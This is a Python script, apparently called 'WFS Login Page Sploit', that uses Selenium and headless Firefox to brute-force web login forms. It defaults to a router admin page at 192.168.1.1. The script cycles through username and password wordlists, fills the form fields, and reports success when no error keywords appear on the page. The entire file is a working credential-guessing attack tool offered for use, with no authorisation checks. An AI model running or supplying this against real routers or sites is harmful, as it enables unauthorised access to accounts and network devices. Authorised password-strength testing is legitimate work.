# chmod +x /PATH-TO/selenium/webdriver/common/linux/selenium-manager

import sys
import time
from selenium import webdriver
from selenium.webdriver.firefox.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.common.exceptions import NoSuchElementException, TimeoutException

# ANSI Colors
YELLOW = "\033[93m"
BLUE = "\033[94m"
GREEN = "\033[92m"
RED = "\033[91m"
RESET = "\033[0m"

lines = [
    "__        _______ ____",
    "\ \      / /  ___/ ___| YOUR",
    " \ \ /\ / /| |_  \___ \ LOGIN",
    "  \ V  V / |  _|  ___) |PAGE",
    "   \_/\_/  |_|   |____/ SPLOIT"
]

for line in lines:
    print(line)

def colored_print(text, color):
    return f"{color}{text}{RESET}"

def get_user_input(default, prompt, color):
    user_input = input(colored_print(prompt, color))
    if not user_input:
        return default
    return user_input

def is_read_only(element):
    return element.get_attribute("readonly") is not None

def wait_for_editable_input(driver, by, value):
    WebDriverWait(driver, 10).until(lambda d: not is_read_only(d.find_element(by, value)))

# Helper function to find element with multiple fallback methods
def find_element_with_fallbacks(driver, by_type, value):
    """
    Try to find an element using different methods in a fallback sequence.
    """
    # Try the primary method first
    try:
        return driver.find_element(by_type, value)
    except NoSuchElementException:
        pass

    # Try generic selectors as fallbacks
    fallback_methods = [
        (By.XPATH, f"//*[contains(@*, '{value}')]"),
        (By.XPATH, "//button[@type='submit']"),
        (By.XPATH, "//input[@type='submit']"),
        (By.XPATH, "//button[contains(@class, 'btn')]"),
        (By.XPATH, "//button[contains(@class, 'login')]"),
        (By.XPATH, "//button[contains(text(), 'Login')]"),
        (By.XPATH, "//button[contains(text(), 'Sign In')]"),
        (By.XPATH, "//input[@value='Login']"),
        (By.XPATH, "//input[@value='Sign In']")
    ]

    for method, selector in fallback_methods:
        try:
            return driver.find_element(method, selector)
        except NoSuchElementException:
            continue

    raise NoSuchElementException(f"Element with '{value}' not found using any method")

def brute(username, password, combinations_tested, total_combinations, driver, url, expression,
          username_element_type, u_name, password_element_type, p_word, button_element_type, button):
    try:
        driver.get(url)
        print(colored_print("\nPage loaded successfully", GREEN))

        print(colored_print("Locating username input field...", BLUE))

        # Use fallback finder for username
        username_input = find_element_with_fallbacks(driver, username_element_type, u_name)
        print(colored_print("Username input field found", YELLOW))

        # Use fallback finder for password
        password_input = find_element_with_fallbacks(driver, password_element_type, p_word)

        # Clear fields and enter credentials
        username_input.clear()
        username_input.send_keys(username)
        password_input.clear()
        password_input.send_keys(password)

        # Submit the form
        try:
            submit_button = find_element_with_fallbacks(driver, button_element_type, button)
            submit_button.click()
            print(colored_print("Form submission successful", GREEN))
        except Exception as e:
            print(colored_print(f"Error clicking submit button: {e}", RED))
            return False

        # Wait for page load
        time.sleep(3)

        driver_lower_content = driver.page_source.lower()

        # Check for successful login
        success = not any(item in driver_lower_content for item in expression)

        if success:
            print("\nBrute Forcing...")
            print("[+] Username: ", username)
            print("[+] Password: ", password)
            print(colored_print("Success! Login successful!", GREEN))
            print("Server Response:", driver.page_source[:500])
            return True
        else:
            print(f"Login failed.")

            # Debug: Show what expressions were found
            found_items = [item for item in expression if item in driver_lower_content]
            if found_items:
                print(f"Error messages found: {', '.join(found_items)}")
            return False
    except TimeoutException:
        print(colored_print("Timeout waiting for page to load", RED))
        return False
    except Exception as e:
        print(colored_print(f"Error using Selenium: {e}", RED))
        return False

def main():
    usage = input("Show URL usage? y/n: ")
    if usage.lower() == "y":
        print("Enter the login page URL, for example: https://site.com:1234/login-page/login.html ")
        print("- The file depends on how the login page was created, simply look at the login page URL and see if it has a file name. If not, just don't put anything after the URL.")
        print("- The port depends on whether the site supports HTTP or HTTPS. If it's on port 443, use HTTPS in the URL. If the site uses port 80, use HTTP in the URL. Or if the site has another service port, simply specify it in the URL.")
        print("URL format: http/https://<url>:<port>/<directory>/<login-file>")
    else:
        pass

    url = get_user_input('http://192.168.1.1', "Router's ip (default: http://192.168.1.1) : ", RESET)
    print("\r")

    expression = {"error", "incorrect", "failure", "try", "again", "invalid", "upgrade", "outdated", "browser", "denied", "unauthorized"}

    u_name = get_user_input("username", "Username html element name (default: username): ", YELLOW)
    username_element_type = get_user_input("i", "Is username element an id or a name? (i/n): ", YELLOW)

    p_word = get_user_input("password", "Password html element name (default: password): ", BLUE)
    password_element_type = get_user_input("i", "Is password element an id or a name? (i/n): ", BLUE)

    button = get_user_input("button", "Button html element name (default: button): ", GREEN)
    button_element_type = get_user_input("i", "Is button element an id or a name? (i/n): ", GREEN)

    if username_element_type == "i":
        username_element_type = By.ID
    elif username_element_type == "n":
        username_element_type = By.NAME

    if password_element_type == "i":
        password_element_type = By.ID
    elif password_element_type == "n":
        password_element_type = By.NAME

    if button_element_type == "i":
        button_element_type = By.ID
    elif button_element_type == "n":
        button_element_type = By.NAME

    options = Options()
    options.headless = True
    driver = webdriver.Firefox(options=options)
    print(colored_print("\rFirefox WebDriver started successfully", YELLOW))

    combinations_tested = 0

    while True:
        usernames_file = input("Usernames file location (default: username.txt): ")
        if not usernames_file:
            usernames_file = "username.txt"
        passwords_file = input("Passwords file location (default: password.txt): ")
        if not passwords_file:
            passwords_file = "password.txt"

        try:
            with open(usernames_file, "r") as user_file:
                usernames = [u.strip() for u in user_file.readlines()]
            with open(passwords_file, "r") as pass_file:
                passwords = [p.strip() for p in pass_file.readlines()]
            break
        except FileNotFoundError:
            print("One or both files not found. Please provide valid file locations.")
        except PermissionError:
            print("Permission denied. Please check file permissions and try again.")
        except Exception as e:
            print(f"An error occurred while loading files: {e}")

    total_combinations = len(usernames) * len(passwords)

    try:
        for username in usernames:
            for password in passwords:
                combinations_tested += 1
                sys.stdout.write("\nCombinations tested: %d/%d" % (combinations_tested, total_combinations))
                sys.stdout.flush()
                success = brute(username, password, combinations_tested, total_combinations, driver, url, expression,
                               username_element_type, u_name, password_element_type, p_word, button_element_type, button)
                if success:
                    sys.exit()
    except KeyboardInterrupt:
        print("\n\033[91mExiting...\033[0m")
    finally:
        driver.quit()

if __name__ == '__main__':
    main()
